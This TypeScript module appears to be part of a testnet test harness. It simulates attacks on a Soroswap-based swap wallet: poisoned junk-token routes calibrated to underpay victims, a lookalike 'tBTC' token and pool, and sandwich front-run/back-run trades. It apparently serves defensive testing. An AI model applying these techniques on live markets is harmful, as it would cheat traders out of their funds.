/**
 * The attacker. Everything here uses only permissionless actions on the same
 * Soroswap factory that Wallet A allow-lists: issue a token, create pairs,
 * add liquidity, swap.
 */
import { randomBytes } from "node:crypto";
import { Address, type Keypair } from "@stellar/stellar-sdk";
import type { Chain } from "@bestex/sdk";
import { ensureSac, sacTransfer, toUnits, type TestAsset } from "./assets.js";
import type { Deployment } from "./deployment.js";
import { addLiquidity, amountOut, getPair, pairState, routerSwap } from "./soroswap.js";

/** A fresh junk token per run, so its pools start from exactly calibrated reserves. */
export async function junkToken(chain: Chain, attacker: Keypair): Promise<TestAsset> {
  const code = `JNK${randomBytes(3).toString("hex").toUpperCase()}`;
  return ensureSac(chain, attacker, code, attacker.publicKey());
}

/** "tBTC" issued by the attacker: same code as the real asset, different issuer → different contract. */
export const lookalikeBtc = (chain: Chain, attacker: Keypair) => ensureSac(chain, attacker, "tBTC", attacker.publicKey());

export interface PoisonedRoute {
  junk: TestAsset;
  path: string[];
  pools: string[];
  /** What the route really pays for the victim's amount (the "aggregator quote"). */
  quotedOut: bigint;
}

/**
 * A1: tUSDC → JUNK → tBTC through two attacker pools, calibrated so that
 * `victimIn` tUSDC returns `fraction` of the oracle fair value. Solves
 * Soroswap's V2 equation for the JUNK/tBTC reserve.
 */
export async function poisonedRoute(
  chain: Chain, attacker: Keypair, mm: Keypair, d: Deployment, victimIn: bigint, fairOut: bigint, fraction = 0.62,
): Promise<PoisonedRoute> {
  const junk = await junkToken(chain, attacker);
  const usdc = d.tokens.tUSDC.sac;
  const btc = d.tokens.tBTC.sac;
  const R = toUnits(10_000); // tUSDC/JUNK depth, and JUNK depth of JUNK/tBTC
  const junkOut = amountOut(victimIn, R, R);
  const target = BigInt(Math.floor(Number(fairOut) * fraction));
  // out = net·Rb / (Rj + net)  ⇒  Rb = out·(Rj + net) / net, with net = in − ceil(3·in/1000)
  const net = junkOut - (junkOut * 3n + 999n) / 1000n;
  const rb = (target * (R + net) + net - 1n) / net;
  // Attacker capital (testnet: lent by the market maker).
  await sacTransfer(chain, mm, d.tokens.tUSDC, attacker.publicKey(), R);
  await sacTransfer(chain, mm, d.tokens.tBTC, attacker.publicKey(), rb);
  await addLiquidity(chain, attacker, d.venues.v1, usdc, junk.sac, R, R);
  await addLiquidity(chain, attacker, d.venues.v1, junk.sac, btc, R, rb);
  const pools = [(await getPair(chain, d.venues.v1, usdc, junk.sac))!, (await getPair(chain, d.venues.v1, junk.sac, btc))!];
  const s1 = await pairState(chain, pools[0]!);
  const s2 = await pairState(chain, pools[1]!);
  const hop1 = amountOut(victimIn, s1.token0 === usdc ? s1.reserve0 : s1.reserve1, s1.token0 === usdc ? s1.reserve1 : s1.reserve0);
  const quotedOut = amountOut(hop1, s2.token0 === junk.sac ? s2.reserve0 : s2.reserve1, s2.token0 === junk.sac ? s2.reserve1 : s2.reserve0);
  return { junk, path: [usdc, junk.sac, btc], pools, quotedOut };
}

/** A3: a tUSDC / lookalike-tBTC pool on the allow-listed factory. */
export async function lookalikePool(chain: Chain, attacker: Keypair, mm: Keypair, d: Deployment): Promise<{ fake: TestAsset; pool: string }> {
  const fake = await lookalikeBtc(chain, attacker);
  let pool = await getPair(chain, d.venues.v1, d.tokens.tUSDC.sac, fake.sac);
  if (!pool) {
    await sacTransfer(chain, mm, d.tokens.tUSDC, attacker.publicKey(), toUnits(10));
    await addLiquidity(chain, attacker, d.venues.v1, d.tokens.tUSDC.sac, fake.sac, toUnits(10), toUnits(100));
    pool = (await getPair(chain, d.venues.v1, d.tokens.tUSDC.sac, fake.sac))!;
  }
  return { fake, pool };
}

/** A2 front-run: buy tBTC on venue 1 until its price is `skewBps` above `fairPrice`. Returns tBTC bought. */
export async function frontRun(chain: Chain, attacker: Keypair, mm: Keypair, d: Deployment, fairPrice: bigint, skewBps: number) {
  const s = await pairState(chain, d.pools.v1);
  const usdcIs0 = s.token0 === d.tokens.tUSDC.sac;
  const [ru, rb] = usdcIs0 ? [s.reserve0, s.reserve1] : [s.reserve1, s.reserve0];
  const target = (fairPrice * BigInt(10_000 + skewBps)) / 10_000n;
  let lo = 0n, hi = ru;
  while (lo < hi) {
    const mid = (lo + hi) / 2n;
    const out = amountOut(mid || 1n, ru, rb);
    if (((ru + mid) * 10n ** 14n) / (rb - out) < target) lo = mid + 1n;
    else hi = mid;
  }
  await sacTransfer(chain, mm, d.tokens.tUSDC, attacker.publicKey(), lo);
  const before = BigInt((await chain.read(d.tokens.tBTC.sac, "balance", [toAddr(attacker.publicKey())])) as bigint);
  const r = await routerSwap(chain, attacker, d.venues.v1, [d.tokens.tUSDC.sac, d.tokens.tBTC.sac], lo);
  const after = BigInt((await chain.read(d.tokens.tBTC.sac, "balance", [toAddr(attacker.publicKey())])) as bigint);
  return { tx: r.hash, usdcIn: lo, btcBought: after - before };
}

/** A2 back-run: sell the tBTC back. */
export async function backRun(chain: Chain, attacker: Keypair, d: Deployment, btcAmount: bigint) {
  return (await routerSwap(chain, attacker, d.venues.v1, [d.tokens.tBTC.sac, d.tokens.tUSDC.sac], btcAmount)).hash;
}

const toAddr = (a: string) => Address.fromString(a).toScVal();
